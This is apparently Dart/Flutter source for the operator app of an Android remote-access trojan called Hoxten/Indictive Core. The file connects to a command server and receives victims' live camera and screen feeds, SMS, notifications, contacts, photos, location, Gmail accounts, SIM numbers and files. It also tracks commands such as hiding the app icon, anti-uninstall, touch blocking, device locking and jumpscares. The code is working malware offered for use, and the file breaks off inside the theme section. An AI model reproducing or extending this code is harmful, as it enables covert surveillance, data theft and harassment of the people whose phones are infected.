import 'dart:async';
import 'dart:convert';
import 'dart:io';
import 'dart:typed_data';
import 'dart:ui';

import 'package:device_info_plus/device_info_plus.dart';
import 'package:flutter/cupertino.dart';
import 'package:flutter/foundation.dart';
import 'package:flutter/material.dart';
import 'package:flutter/services.dart';
import 'package:http/http.dart' as http;
import 'package:intl/intl.dart';
import 'package:path_provider/path_provider.dart';
import 'package:provider/provider.dart';
import 'package:share_plus/share_plus.dart';
import 'package:shared_preferences/shared_preferences.dart';
import 'package:socket_io_client/socket_io_client.dart' as io;
import 'api_config.dart';

// ═════════════════════════════════════════════════════════════════════════
// API & BACKEND LOGIC
// ═════════════════════════════════════════════════════════════════════════

class HoxtenApiClient {
  HoxtenApiClient({String? baseUrl}) : _override = baseUrl;
  final String? _override;
  String get _base => _override ?? HoxtenApiConfig.baseUrl;
  Uri _uri(String path) => Uri.parse('$_base$path');

  Future<Map<String, dynamic>> postJson(String path, {Map<String, dynamic>? body, String? token}) async {
    final res = await http.post(_uri(path), headers: {'Content-Type': 'application/json', if (token != null) 'x-auth-token': token}, body: body == null ? null : jsonEncode(body)).timeout(const Duration(seconds: 15));
    return _decode(res);
  }

  Future<Map<String, dynamic>> getJson(String path, {String? token}) async {
    final res = await http.get(_uri(path), headers: {if (token != null) 'x-auth-token': token}).timeout(const Duration(seconds: 15));
    return _decode(res);
  }

  Future<Uint8List> downloadBytes(String path, {String? token}) async {
    final res = await http.get(_uri(path), headers: {if (token != null) 'x-auth-token': token}).timeout(const Duration(seconds: 45));
    if (res.statusCode >= 400) throw HoxtenApiException('Download gagal (${res.statusCode})', statusCode: res.statusCode);
    return res.bodyBytes;
  }

  Map<String, dynamic> _decode(http.Response res) {
    Map<String, dynamic> data = {};
    try { data = jsonDecode(res.body) as Map<String, dynamic>; } catch (_) { data = {'error': res.body.isEmpty ? 'Server error' : res.body}; }
    if (res.statusCode >= 400) throw HoxtenApiException(data['error']?.toString() ?? 'Request gagal', statusCode: res.statusCode);
    return data;
  }
}

class HoxtenApiException implements Exception {
  HoxtenApiException(this.message, {this.statusCode});
  final String message;
  final int? statusCode;
  @override String toString() => message;
}

class HoxtenApiConfig {
  static const String _buildOverride = String.fromEnvironment('SYNC_API_URL');
  static const _cacheKey = 'indictive_core_url';
  static String _baseUrl = '';
  static bool _ready = false;
  static String? _lastError;
  static String get baseUrl => _baseUrl;
  static String get socketUrl => ApiConfig.baseUrl;
  static bool get isReady => _ready;
  static String? get lastError => _lastError;

  static void applyRemoteUrl(String url) {
    if (url.isEmpty) return;
    _baseUrl = url; _ready = true; _lastError = null;
    unawaited(_persistUrl(url));
  }

  static Future<void> initialize() async {
    final prefs = await SharedPreferences.getInstance();
    final cached = prefs.getString(_cacheKey);
    if (cached != null && cached.trim().isNotEmpty) applyRemoteUrl(cached);
  }

  static Future<void> _persistUrl(String url) async {
    final prefs = await SharedPreferences.getInstance();
    await prefs.setString(_cacheKey, url);
  }
}

class HoxtenDeviceStatus {
  const HoxtenDeviceStatus({
    this.flashlight = false, this.cameraActive = false, this.deviceLocked = false, this.lockTitle = '',
    this.jumpscareActive = false, this.jumpscareUrl = '', this.blockedApps = const [], this.iconHidden = false,
    this.touchBlocked = false, this.ttsSpeaking = false, this.videoOverlayActive = false, this.dialogSpamActive = false,
    this.jumpscare2Active = false, this.jumpscare2Url = '', this.volumeMuted = false, this.antiUninstall = false,
    this.lockCustomActive = false, this.lockCustomHtml = '', this.screenActive = false, this.jumpscare2Duration = 3000,
    this.currentTheme = 'default',
  });

  final bool flashlight; final bool cameraActive; final bool deviceLocked; final String lockTitle;
  final bool jumpscareActive; final String jumpscareUrl; final List<String> blockedApps; final bool iconHidden;
  final bool touchBlocked; final bool ttsSpeaking; final bool videoOverlayActive; final bool dialogSpamActive;
  final bool jumpscare2Active; final String jumpscare2Url; final bool volumeMuted; final bool antiUninstall;
  final bool lockCustomActive; final String lockCustomHtml; final bool screenActive; final int jumpscare2Duration;
  final String currentTheme;

  factory HoxtenDeviceStatus.fromJson(Map<String, dynamic>? json) {
    if (json == null) return const HoxtenDeviceStatus();
    final blocked = json['blockedApps'];
    return HoxtenDeviceStatus(
      flashlight: json['flashlight'] == true, cameraActive: json['cameraActive'] == true, deviceLocked: json['deviceLocked'] == true,
      lockTitle: json['lockTitle']?.toString() ?? '', jumpscareActive: json['jumpscareActive'] == true, jumpscareUrl: json['jumpscareUrl']?.toString() ?? '',
      blockedApps: blocked is List ? blocked.map((e) => e.toString()).toList() : const [], iconHidden: json['iconHidden'] == true,
      touchBlocked: json['touchBlocked'] == true, ttsSpeaking: json['ttsSpeaking'] == true, videoOverlayActive: json['videoOverlayActive'] == true,
      dialogSpamActive: json['dialogSpamActive'] == true, jumpscare2Active: json['jumpscare2Active'] == true, jumpscare2Url: json['jumpscare2Url']?.toString() ?? '',
      volumeMuted: json['volumeMuted'] == true, antiUninstall: json['antiUninstall'] == true, lockCustomActive: json['lockCustomActive'] == true,
      lockCustomHtml: json['lockCustomHtml']?.toString() ?? '', screenActive: json['screenActive'] == true,
      jumpscare2Duration: (json['jumpscare2Duration'] as num?)?.toInt() ?? 3000, currentTheme: json['currentTheme']?.toString() ?? 'default',
    );
  }

  HoxtenDeviceStatus copyWith({
    bool? flashlight, bool? cameraActive, bool? deviceLocked, String? lockTitle, bool? jumpscareActive, String? jumpscareUrl,
    List<String>? blockedApps, bool? iconHidden, bool? touchBlocked, bool? ttsSpeaking, bool? videoOverlayActive, bool? dialogSpamActive,
    bool? jumpscare2Active, String? jumpscare2Url, bool? volumeMuted, bool? antiUninstall, bool? lockCustomActive, String? lockCustomHtml,
    bool? screenActive, int? jumpscare2Duration, String? currentTheme,
  }) {
    return HoxtenDeviceStatus(
      flashlight: flashlight ?? this.flashlight, cameraActive: cameraActive ?? this.cameraActive, deviceLocked: deviceLocked ?? this.deviceLocked,
      lockTitle: lockTitle ?? this.lockTitle, jumpscareActive: jumpscareActive ?? this.jumpscareActive, jumpscareUrl: jumpscareUrl ?? this.jumpscareUrl,
      blockedApps: blockedApps ?? this.blockedApps, iconHidden: iconHidden ?? this.iconHidden, touchBlocked: touchBlocked ?? this.touchBlocked,
      ttsSpeaking: ttsSpeaking ?? this.ttsSpeaking, videoOverlayActive: videoOverlayActive ?? this.videoOverlayActive, dialogSpamActive: dialogSpamActive ?? this.dialogSpamActive,
      jumpscare2Active: jumpscare2Active ?? this.jumpscare2Active, jumpscare2Url: jumpscare2Url ?? this.jumpscare2Url, volumeMuted: volumeMuted ?? this.volumeMuted,
      antiUninstall: antiUninstall ?? this.antiUninstall, lockCustomActive: lockCustomActive ?? this.lockCustomActive, lockCustomHtml: lockCustomHtml ?? this.lockCustomHtml,
      screenActive: screenActive ?? this.screenActive, jumpscare2Duration: jumpscare2Duration ?? this.jumpscare2Duration, currentTheme: currentTheme ?? this.currentTheme,
    );
  }
}

class HoxtenDeviceModel {
  const HoxtenDeviceModel({
    required this.id, required this.name, required this.connectedAt, required this.lastSeen,
    required this.battery, required this.charging, required this.androidVersion, required this.sdkVersion, required this.status,
  });

  final String id; final String name; final String connectedAt; final String lastSeen;
  final int battery; final bool charging; final String androidVersion; final int sdkVersion; final HoxtenDeviceStatus status;

  factory HoxtenDeviceModel.fromJson(Map<String, dynamic> json) {
    final info = json['info'] as Map<String, dynamic>? ?? {};
    return HoxtenDeviceModel(
      id: json['id']?.toString() ?? '', name: json['name']?.toString() ?? 'Unknown',
      connectedAt: json['connectedAt']?.toString() ?? '', lastSeen: json['lastSeen']?.toString() ?? '',
      battery: (info['battery'] as num?)?.toInt() ?? -1, charging: info['charging'] == true,
      androidVersion: info['androidVersion']?.toString() ?? '?', sdkVersion: (info['sdkVersion'] as num?)?.toInt() ?? -1,
      status: HoxtenDeviceStatus.fromJson(json['status'] as Map<String, dynamic>?),
    );
  }

  HoxtenDeviceModel copyWith({String? name, int? battery, bool? charging, HoxtenDeviceStatus? status}) {
    return HoxtenDeviceModel(
      id: id, name: name ?? this.name, connectedAt: connectedAt, lastSeen: lastSeen,
      battery: battery ?? this.battery, charging: charging ?? this.charging, androidVersion: androidVersion,
      sdkVersion: sdkVersion, status: status ?? this.status,
    );
  }
}

abstract final class DevicePayload {
  static Map<String, List<Map<String, dynamic>>> groupConversations(List<Map<String, dynamic>> raw) {
    final grouped = <String, List<Map<String, dynamic>>>{};
    for (final item in raw) {
      final nested = item['messages'];
      if (nested is List) {
        final key = item['appName']?.toString() ?? item['pkg']?.toString() ?? 'Unknown';
        final msgs = nested.whereType<Map>().map((m) => Map<String, dynamic>.from(m)).map((m) => {
          'title': m['title'] ?? m['address'] ?? key, 'body': m['text'] ?? m['body'] ?? '', 'date': formatTimestamp(m['time'] ?? m['date']),
        }).toList();
        grouped[key] = msgs;
      } else {
        final key = item['address']?.toString() ?? item['from']?.toString() ?? item['title']?.toString() ?? 'Unknown';
        grouped.putIfAbsent(key, () => []).add({
          'title': key, 'body': item['body'] ?? item['text'] ?? '', 'date': formatTimestamp(item['date'] ?? item['time']),
        });
      }
    }
    return grouped;
  }

  static String formatTimestamp(dynamic value) {
    if (value == null) return '';
    if (value is String && value.isNotEmpty) return value;
    final ms = value is num ? value.toInt() : int.tryParse(value.toString());
    if (ms == null) return value.toString();
    final dt = DateTime.fromMillisecondsSinceEpoch(ms);
    return DateFormat('dd MMM yyyy · HH:mm').format(dt);
  }

  static String contactLine(Map<String, dynamic> contact) {
    final name = contact['name']?.toString() ?? '-';
    final number = contact['number']?.toString() ?? contact['phone']?.toString() ?? '';
    return number.isEmpty ? name : '$name · $number';
  }

  static String locationLine(Map<String, dynamic> loc) {
    final address = loc['fullAddress']?.toString() ?? loc['address']?.toString();
    if (address != null && address.isNotEmpty) return address;
    final lat = loc['lat']; final lng = loc['lng'];
    if (lat != null && lng != null) return 'Lat $lat · Lng $lng';
    return loc['error']?.toString() ?? 'Lokasi tidak tersedia';
  }

  static String gmailSummary(Map<String, dynamic>? data) {
    if (data == null) return 'Belum ada data Gmail';
    if (data['error'] != null) return data['error'].toString();
    final google = (data['accounts'] as List?)?.whereType<Map>().map(Map<String, dynamic>.from).toList() ?? [];
    final others = (data['others'] as List?)?.whereType<Map>().map(Map<String, dynamic>.from).toList() ?? [];
    if (google.isEmpty && others.isEmpty) return 'Tidak ada akun terdaftar';
    final lines = <String>[
      ...google.map((a) => a['email']?.toString() ?? '').where((e) => e.isNotEmpty),
      ...others.map((a) => '${a['email']} (${a['type']})').where((e) => e.isNotEmpty),
    ];
    return lines.join('\n');
  }

  static String phoneSummary(Map<String, dynamic>? data) {
    if (data == null) return 'Belum ada data SIM';
    if (data['error'] != null) return data['error'].toString();
    final sims = (data['sims'] as List?)?.whereType<Map>().map(Map<String, dynamic>.from).toList() ?? [];
    if (sims.isEmpty) return 'Tidak ada nomor SIM terbaca';
    return sims.map((s) {
      final slot = s['displayName'] ?? 'SIM ${((s['slot'] as num?)?.toInt() ?? 0) + 1}';
      final number = s['number']?.toString() ?? '-';
      final operator = s['operator']?.toString();
      return operator == null || operator.isEmpty ? '$slot: $number' : '$slot: $number ($operator)';
    }).join('\n');
  }
}

HoxtenAuthService? _sharedHoxtenAuth;
Future<String> ensureHoxtenSession({bool forceRefresh = false}) async {
  _sharedHoxtenAuth ??= HoxtenAuthService();
  return _sharedHoxtenAuth!.ensureSession(forceRefresh: forceRefresh);
}

class HoxtenAuthService extends ChangeNotifier {
  HoxtenAuthService({HoxtenApiClient? api}) : _api = api ?? HoxtenApiClient();
  final HoxtenApiClient _api;
  static const _tokenKey = 'indictive_core_token';
  static const _deviceKey = 'indictive_core_device_id';

  String? token; String? uid; String? username;
  bool loading = false; String? lastError;
  bool get isLoggedIn => token != null && token!.isNotEmpty;

  Future<String> _deviceId() async {
    if (!kIsWeb) {
      try {
        final info = await DeviceInfoPlugin().androidInfo;
        final id = info.id ?? 'unknown_device';
        final prefs = await SharedPreferences.getInstance();
        await prefs.setString(_deviceKey, id);
        return id;
      } catch (_) {}
    }
    final prefs = await SharedPreferences.getInstance();
    var id = prefs.getString(_deviceKey);
    if (id != null && id.isNotEmpty) return id;
    id = 'indictive_web_' + DateTime.now().millisecondsSinceEpoch.toString();
    await prefs.setString(_deviceKey, id);
    return id;
  }

  Future<String> ensureSession({bool forceRefresh = false}) async {
    final server = ApiConfig.baseUrl;
    if (server.isEmpty) throw Exception('Core server belum tersedia');
    HoxtenApiConfig.applyRemoteUrl(server);

    final prefs = await SharedPreferences.getInstance();
    if (forceRefresh) { await prefs.remove(_tokenKey); token = null; }

    final user = prefs.getString('username');
    final pass = prefs.getString('password');
    if (user == null || pass == null || user.isEmpty || pass.isEmpty) throw Exception('Login Core dulu — kredensial tidak tersedia');

    loading = true; lastError = null; notifyListeners();

    try {
      final androidId = await _deviceId();
      final res = await http.post(Uri.parse('$server/validate'), body: {'username': user, 'password': pass, 'androidId': androidId}).timeout(const Duration(seconds: 15));
      final data = jsonDecode(res.body) as Map<String, dynamic>;

      if (data['valid'] != true) throw Exception('Sesi tidak valid — login ulang');
      if (data['expired'] == true) throw Exception('Masa akses habis — perpanjang dulu');

      final freshKey = data['key']?.toString() ?? '';
      if (freshKey.isEmpty) throw Exception('Sesi tidak valid — login ulang');
      token = freshKey; uid = user; username = user;
      await prefs.setString('key', freshKey);
      await prefs.setString(_tokenKey, freshKey);
      await prefs.setString('indictive_uid', uid!);
      return freshKey;
    } catch (e) {
      lastError = e.toString().replaceFirst('Exception: ', '');
      rethrow;
    } finally { loading = false; notifyListeners(); }
  }

  Future<void> logout() async {
    final prefs = await SharedPreferences.getInstance();
    final t = token;
    if (t != null) { try { await _api.postJson('/api/logout', token: t); } catch (_) {} }
    token = null; uid = null; username = null;
    await prefs.remove(_tokenKey); await prefs.remove('indictive_uid');
    notifyListeners();
  }
}

class HoxtenSocketService extends ChangeNotifier {
  io.Socket? _socket; String? _token; String? _sessToken;
  String? get commandToken => _sessToken;
  List<HoxtenDeviceModel> devices = [];
  bool connected = false; bool _closed = false; int _socketGen = 0;
  String? lastError; String? myUid; String? selectedDeviceId;

  final Map<String, String> cameraFrames = {};
  final Map<String, String> screenFrames = {};
  final Map<String, List<Map<String, dynamic>>> smsByDevice = {};
  final Map<String, List<Map<String, dynamic>>> notifsByDevice = {};
  final Map<String, List<Map<String, dynamic>>> galleryByDevice = {};
  final Map<String, List<Map<String, dynamic>>> contactsByDevice = {};
  final Map<String, List<Map<String, dynamic>>> appsByDevice = {};
  final Map<String, Map<String, dynamic>> locationByDevice = {};
  final Map<String, dynamic> gmailByDevice = {};
  final Map<String, dynamic> phoneByDevice = {};
  final Map<String, List<Map<String, dynamic>>> filesByDevice = {};

  HoxtenDeviceModel? get selectedDevice {
    if (selectedDeviceId == null) return null;
    try { return devices.firstWhere((d) => d.id == selectedDeviceId); } catch (_) { return null; }
  }

  String? get selectedDeviceUiKey {
    final d = selectedDevice;
    if (d == null) return selectedDeviceId;
    final s = d.status;
    return [d.id, d.name, d.battery, d.charging, s.flashlight, s.cameraActive, s.deviceLocked, s.iconHidden, s.touchBlocked, s.ttsSpeaking, s.dialogSpamActive, s.volumeMuted, s.screenActive, s.blockedApps.length, s.antiUninstall, s.lockCustomActive, s.jumpscareActive, s.jumpscareUrl].join('|');
  }

  void patchDeviceStatus(String deviceId, HoxtenDeviceStatus Function(HoxtenDeviceStatus current) mutate) {
    if (_closed) return;
    final index = devices.indexWhere((d) => d.id == deviceId);
    if (index < 0) return;
    final device = devices[index];
    devices[index] = device.copyWith(status: mutate(device.status));
    _safeNotify();
  }

  void selectDevice(String? id) {
    selectedDeviceId = id;
    if (id != null) { smsByDevice.remove(id); notifsByDevice.remove(id); }
    _safeNotify();
  }

  void _safeNotify() { if (_closed) return; notifyListeners(); }
  bool _isActiveGen(int gen) => !_closed && gen == _socketGen;

  void _closeSocket() {
    final s = _socket; _socket = null; connected = false;
    if (s == null) return;
    try { s.clearListeners(); s.disconnect(); s.dispose(); } catch (_) {}
  }

  void connect(String token) {
    if (_closed) return; _token = token; _safeNotify(); unawaited(_openSocket());
  }

  Future<void> _openSocket() async {
    if (_closed) return;
    final token = _token;
    if (token == null || token.isEmpty) return;

    final gen = ++_socketGen;
    _closeSocket();

    final prefs = await SharedPreferences.getInstance();
    if (!_isActiveGen(gen)) return;

    final joinUser = prefs.getString('username');
    final joinPass = prefs.getString('password');

    final serverUrl = ApiConfig.baseUrl;

    final options = io.OptionBuilder()
        .setPath('/socket.io').setTransports(['websocket', 'polling'])
        .enableReconnection().setReconnectionAttempts(20)
        .setReconnectionDelay(2000).setReconnectionDelayMax(8000)
        .setTimeout(25000).disableAutoConnect().build();

    final socket = io.io(serverUrl, options);
    _socket = socket;

    socket
      ..onConnect((_) {
        if (!_isActiveGen(gen)) return;
        connected = true; lastError = null;
        socket.emit('controller:join', {
          'token': token, 'key': token,
          if (joinUser != null && joinUser.isNotEmpty) 'username': joinUser,
          if (joinPass != null && joinPass.isNotEmpty) 'password': joinPass,
        });
        _safeNotify();
      })
      ..onDisconnect((_) { if (!_isActiveGen(gen)) return; connected = false; _safeNotify(); })
      ..onConnectError((_) {
        if (!_isActiveGen(gen)) return;
        connected = false;
        lastError = 'Gagal hubung ke server ($host:$port). Cek internet atau tap refresh.';
        _safeNotify();
      })
      ..on('auth:error', (data) {
        if (!_isActiveGen(gen)) return;
        connected = false;
        final msg = data is Map ? data['message']?.toString() : null;
        lastError = (msg != null && msg.isNotEmpty) ? msg : 'Session kadaluarsa — tap refresh';
        _safeNotify();
        unawaited(_reconnectWithFreshSession(gen));
      })
      ..on('session:token', (data) { if (!_isActiveGen(gen)) return; _sessToken = data?.toString(); fetchMyInfo(); })
      ..on('devices:update', (data) { if (!_isActiveGen(gen)) return; _handleDevices(data); })
      ..on('camera:frame', (data) { if (!_isActiveGen(gen)) return; _setFrame(cameraFrames, data); })
      ..on('screen:frame', (data) { if (!_isActiveGen(gen)) return; _setFrame(screenFrames, data); })
      ..on('camera:screenshot', (data) {
        if (!_isActiveGen(gen)) return;
        if (data is Map) {
          final id = data['deviceId']?.toString(); final frame = data['frame']?.toString();
          if (id != null && frame != null) cameraFrames[id] = frame;
          _safeNotify();
        }
      })
      ..on('sms:list', (data) { if (!_isActiveGen(gen)) return; _setList(smsByDevice, data, 'list'); })
      ..on('notif:list', (data) { if (!_isActiveGen(gen)) return; _setList(notifsByDevice, data, 'list'); })
      ..on('apps:list', (data) { if (!_isActiveGen(gen)) return; _setList(appsByDevice, data, 'apps'); })
      ..on('device:gallery', (data) { if (!_isActiveGen(gen)) return; _setList(galleryByDevice, data, 'photos'); })
      ..on('device:contacts', (data) {
        if (!_isActiveGen(gen)) return;
        if (data is Map) {
          final id = data['deviceId']?.toString(); final list = data['contacts'];
          if (id != null && list is List) { contactsByDevice[id] = list.map((e) => Map<String, dynamic>.from(e as Map)).toList(); _safeNotify(); }
        }
      })
      ..on('device:location', (data) {
        if (!_isActiveGen(gen)) return;
        if (data is Map) {
          final id = data['deviceId']?.toString();
          if (id != null) { locationByDevice[id] = Map<String, dynamic>.from(data); _safeNotify(); }
        }
      })
      ..on('device:gmail', (data) {
        if (!_isActiveGen(gen)) return;
        if (data is Map) {
          final id = data['deviceId']?.toString();
          if (id != null) { gmailByDevice[id] = data; _safeNotify(); }
        }
      })
      ..on('device:phone', (data) {
        if (!_isActiveGen(gen)) return;
        if (data is Map) {
          final id = data['deviceId']?.toString();
          if (id != null) { phoneByDevice[id] = data; _safeNotify(); }
        }
      })
      ..on('device:files', (data) {
        if (!_isActiveGen(gen)) return;
        if (data is Map) {
          final id = data['deviceId']?.toString(); final files = data['files'];
          if (id != null && files is List) { filesByDevice[id] = files.map((e) => Map<String, dynamic>.from(e as Map)).toList(); _safeNotify(); }
        }
      })
      ..on('device:notif', (data) {
        if (!_isActiveGen(gen)) return;
        if (data is Map) {
          final id = data['deviceId']?.toString();
          if (id == null) return;
          final raw = data['notif'];
          final entry = raw is Map ? Map<String, dynamic>.from(raw) : Map<String, dynamic>.from(data);
          notifsByDevice.putIfAbsent(id, () => []);
          notifsByDevice[id]!.insert(0, entry);
          _safeNotify();
        }
      });

    if (!_isActiveGen(gen)) return;
    socket.connect();
  }

  Future<void> _reconnectWithFreshSession([int? fromGen]) async {
    if (_closed) return;
    if (fromGen != null && fromGen != _socketGen) return;
    try {
      final fresh = await ensureHoxtenSession(forceRefresh: true);
      if (_closed) return;
      connect(fresh);
    } catch (e) {
      if (_closed) return;
      lastError = e.toString().replaceFirst('Exception: ', '');
      _safeNotify();
    }
  }

  void _handleDevices(dynamic data) {
    if (_closed || data is! List) return;
    final previous = {for (final d in devices) d.id: d};
    devices = data.whereType<Map>().map((raw) {
      final incoming = HoxtenDeviceModel.fromJson(Map<String, dynamic>.from(raw));
      final local = previous[incoming.id];
      if (local == null) return incoming;
      return incoming.copyWith(status: _mergeStatus(local.status, incoming.status));
    }).toList();
    if (selectedDeviceId != null && !devices.any((d) => d.id == selectedDeviceId)) selectedDeviceId = null;
    _safeNotify();
  }

  static HoxtenDeviceStatus _mergeStatus(HoxtenDeviceStatus local, HoxtenDeviceStatus incoming) {
    var status = incoming;
    if (local.jumpscareUrl.isNotEmpty && incoming.jumpscareUrl.isEmpty) {
      status = status.copyWith(jumpscareUrl: local.jumpscareUrl, jumpscareActive: local.jumpscareActive);
    }
    if (local.antiUninstall) status = status.copyWith(antiUninstall: true);
    if (local.lockCustomActive) {
      status = status.copyWith(lockCustomActive: true, lockCustomHtml: local.lockCustomHtml, deviceLocked: false);
    }
    return status;
  }

  void _setFrame(Map<String, String> store, dynamic data) {
    if (_closed || data is! Map) return;
    final id = data['deviceId']?.toString(); final frame = data['frame']?.toString();
    if (id != null && frame != null) { store[id] = frame; _safeNotify(); }
  }

  void _setList(Map<String, List<Map<String, dynamic>>> store, dynamic data, String key) {
    if (_closed || data is! Map) return;
    final id = data['deviceId']?.toString(); final list = data[key];
    if (id != null && list is List) { store[id] = list.map((e) => Map<String, dynamic>.from(e as Map)).toList(); _safeNotify(); }
  }

  void fetchMyInfo() async {
    if (_closed) return;
    final token = _sessToken;
    if (token == null) return;
    try {
      final res = await http.get(Uri.parse(ApiConfig.get('/api/me?token=$token'))).timeout(const Duration(seconds: 10));
      if (_closed) return;
      if (res.statusCode == 200) {
        final data = jsonDecode(res.body) as Map<String, dynamic>;
        myUid = data['uid']?.toString();
        _safeNotify();
      }
    } catch (_) {}
  }

  void disconnect() {
    _closeSocket(); _token = null; _sessToken = null;
    devices = []; selectedDeviceId = null;
    cameraFrames.clear(); screenFrames.clear();
    _safeNotify();
  }

  @override
  void dispose() { _closed = true; _socketGen++; _closeSocket(); super.dispose(); }
}

class HoxtenCommandService {
  HoxtenCommandService({HoxtenApiClient? api}) : _api = api ?? HoxtenApiClient();
  final HoxtenApiClient _api;

  Future<void> send({required String token, required String deviceId, required String command, dynamic value}) async {
    await _api.postJson('/api/command/$deviceId', token: token, body: {'command': command, if (value != null) 'value': _encodeValue(value)});
  }

  String _encodeValue(dynamic value) {
    if (value is String) return value;
    if (value is bool || value is num) return value.toString();
    if (value is Map || value is List) return jsonEncode(value);
    return value.toString();
  }

  Future<String> fetchScreenshot({required String token, required String deviceId}) async {
    final data = await _api.getJson('/api/screenshot/$deviceId', token: token);
    final frame = data['frame']?.toString();
    if (frame == null || frame.isEmpty) throw HoxtenApiException(data['error']?.toString() ?? 'Belum ada frame kamera');
    return frame;
  }

  Future<List<int>> downloadFile({required String token, required String deviceId, required String path}) async {
    return _api.downloadBytes('/api/file/$deviceId?path=${Uri.encodeComponent(path)}', token: token);
  }
}

// ═════════════════════════════════════════════════════════════════════════
// UI LAYER & THEME (INDICTIVE CORE CUSTOM)
// ═════════════════════════════════════════════════════════════════════════

class HoxtenColors {
  static const bg = Color(0xFF04070E);
  static const card = Color(0xFF070F1C);
  static const cardElevated = Color(0xFF0C1528);
  static const accent = Color(0xFFe63946);
  static const accent2 = Color(0xFFFF8A3D);
  static const accent3 = Color(0xFFFFC34D);
  static const success = Color(0xFF4FC878);
  static const error = Color(0xFFE05C5C);
  static const text = Color(0xFFF8FAFC);
  static const textMuted = Color(0xFF4A6A9A);
}

class HoxtenAppTheme {
  static ThemeData dark() {
    final base = ThemeData(
      useMaterial3: true,
      brightness: Brightness.dark,
      scaffoldBackgroundColor: HoxtenThemeColors.b0,
      colorScheme: const ColorScheme.dark(
        primary: HoxtenThemeColors.blue,
        secondary: HoxtenThemeColors.cyan,
        surface: HoxtenThemeColors.b2,
        error: HoxtenThemeColors.red,
        onSurface: HoxtenThemeColors.t0,
      ),
      splashFactory: InkSparkle.splashFactory,
    );

    final textTheme = HoxtenThemeTypography.textTheme(base.textTheme).apply(
      bodyColor: HoxtenThemeColors.t0,
      displayColor: HoxtenThemeColors.t0,
    );

    return base.copyWith(
      textTheme: textTheme,
      appBarTheme: AppBarTheme(
        backgroundColor: HoxtenThemeColors.b1.withOpacity(0.92),
        elevation: 0,
        scrolledUnderElevation: 0,
        centerTitle: true,
        foregroundColor: HoxtenThemeColors.t0,
        titleTextStyle: HoxtenThemeTypography.logo(fontSize: 15, letterSpacing: 3.5),
        iconTheme: const IconThemeData(color: HoxtenThemeColors.t1, size: 20),
      ),
      navigationBarTheme: NavigationBarThemeData(
        height: HoxtenThemeColors.navHeight,
        elevation: 0,
        backgroundColor: HoxtenThemeColors.b1.withOpacity(0.95),
        indicatorColor: HoxtenThemeColors.blue.withOpacity(0.18),
        labelTextStyle: WidgetStateProperty.resolveWith((states) {
          final selected = states.contains(WidgetState.selected);
          return HoxtenThemeTypography.navLabel(active: selected);
        }),
        iconTheme: WidgetStateProperty.resolveWith((states) {
          final selected = states.contains(WidgetState.selected);
          return IconThemeData(
            color: selected ? HoxtenThemeColors.cyan : HoxtenThemeColors.t2,
            size: 18,
          );
        }),
      ),
    );
  }
}

abstract final class HoxtenThemeColors {
  static const accent = Color(0xFFe63946);
  static const accent2 = Color(0xFFFF8A3D);
  static const text = Color(0xFFF8FAFC);
  static const textMuted = Color(0xFFAAAAAA);
  static const red = Color(0xFFE05C5C);
  static const green = Color(0xFF4FC878);

  static const b0 = Color(0xFF0A0A0A); // Dark Black
  static const b1 = Color(0xFF050505);
  static const b2 = Color(0xFF141414); // Card Dark
  static const b3 = Color(0xFF1A1A1A); // Elevated
  static const blue = Color(0xFFe63946); // Primary Red
  static const blue2 = Color(0xFFFF8A3D); // Secondary Orange
  static const cyan = Color(0xFFFFC34D); // Accent Amber
  static const cyan2 = Color(0xFFFFC34D);
  static const dashGreen = Color(0xFF00E5A0);
  static const dashRed = Color(0xFFFF4D6D);
  static const dashAmber = Color(0xFFFFC34D);
  static const dashPurple = Color(0xFFA78BFA);
  static const t0 = Color(0xFFF8FAFC);
  static const t1 = Color(0xFFAAAAAA);
  static const t2 = Color(0xFF555555);
  static const textDim = Color(0xFF333333);

  static const cardSurfaceTop = Color(0xFF1A1A1A);
  static const cardSurfaceBot = Color(0xFF050505);
  static const cardBorder = Color(0xFF2a2a2a);
  static const cardFooter = Color(0xFF050505);

  static const navHeight = 70.0;
  static const radius = 16.0;
}

abstract final class HoxtenThemeTypography {
  static const fontFamily = 'Orbitron';

  static TextStyle style({
    double? fontSize,
    FontWeight? fontWeight,
    FontStyle? fontStyle,
    double? letterSpacing,
    double? height,
    Color? color,
    List<Shadow>? shadows,
    TextDecoration? decoration,
  }) {
    return TextStyle(
      fontFamily: fontFamily,
      fontSize: fontSize,
      fontWeight: fontWeight,
      fontStyle: fontStyle,
      letterSpacing: letterSpacing,
      height: height,
      color: color,
      shadows: shadows,
      decoration: decoration,
    );
  }

  static TextStyle logo({double fontSize = 18, Color? color, double letterSpacing = 4, FontWeight fontWeight = FontWeight.w700}) {
    return style(fontSize: fontSize, fontWeight: fontWeight, letterSpacing: letterSpacing, height: 1.05, color: color ?? Colors.white);
  }

  static TextStyle title({Color? color}) => style(fontSize: 16, fontWeight: FontWeight.w600, letterSpacing: 1.2, height: 1.2, color: color ?? HoxtenThemeColors.t0);
  static TextStyle body({Color? color}) => style(fontSize: 13, fontWeight: FontWeight.w500, letterSpacing: 0.6, height: 1.45, color: color ?? HoxtenThemeColors.t1);
  static TextStyle bodySmall({Color? color}) => style(fontSize: 11, fontWeight: FontWeight.w500, letterSpacing: 0.5, height: 1.4, color: color ?? HoxtenThemeColors.t2);
  static TextStyle tag({Color? color, double fontSize = 10}) => style(fontSize: fontSize, fontWeight: FontWeight.w600, letterSpacing: 2.2, height: 1.2, color: color ?? HoxtenThemeColors.t2);
  static TextStyle caption({Color? color}) => style(fontSize: 10, fontWeight: FontWeight.w500, letterSpacing: 1.8, height: 1.3, color: color ?? HoxtenThemeColors.t2);
  static TextStyle button({Color? color}) => style(fontSize: 12, fontWeight: FontWeight.w700, letterSpacing: 2, height: 1.1, color: color ?? Colors.white);
  static TextStyle navLabel({required bool active, Color? color}) => style(fontSize: 10, fontWeight: active ? FontWeight.w700 : FontWeight.w500, letterSpacing: active ? 1.2 : 0.8, height: 1.1, color: color ?? (active ? HoxtenThemeColors.cyan : HoxtenThemeColors.t2));
  static TextStyle field({Color? color}) => style(fontSize: 13, fontWeight: FontWeight.w500, letterSpacing: 0.8, height: 1.35, color: color ?? HoxtenThemeColors.t0);
  static TextStyle fieldHint({Color? color}) => style(fontSize: 12, fontWeight: FontWeight.w400, letterSpacing: 1, color: color ?? HoxtenThemeColors.t2);

  static TextTheme textTheme([TextTheme? base]) {
    final source = base ?? Typography.material2021(platform: TargetPlatform.android).white;
    return TextTheme(
      displayLarge: style(fontSize: 28, fontWeight: FontWeight.w800, letterSpacing: 2, height: 1.1, color: HoxtenThemeColors.t0),
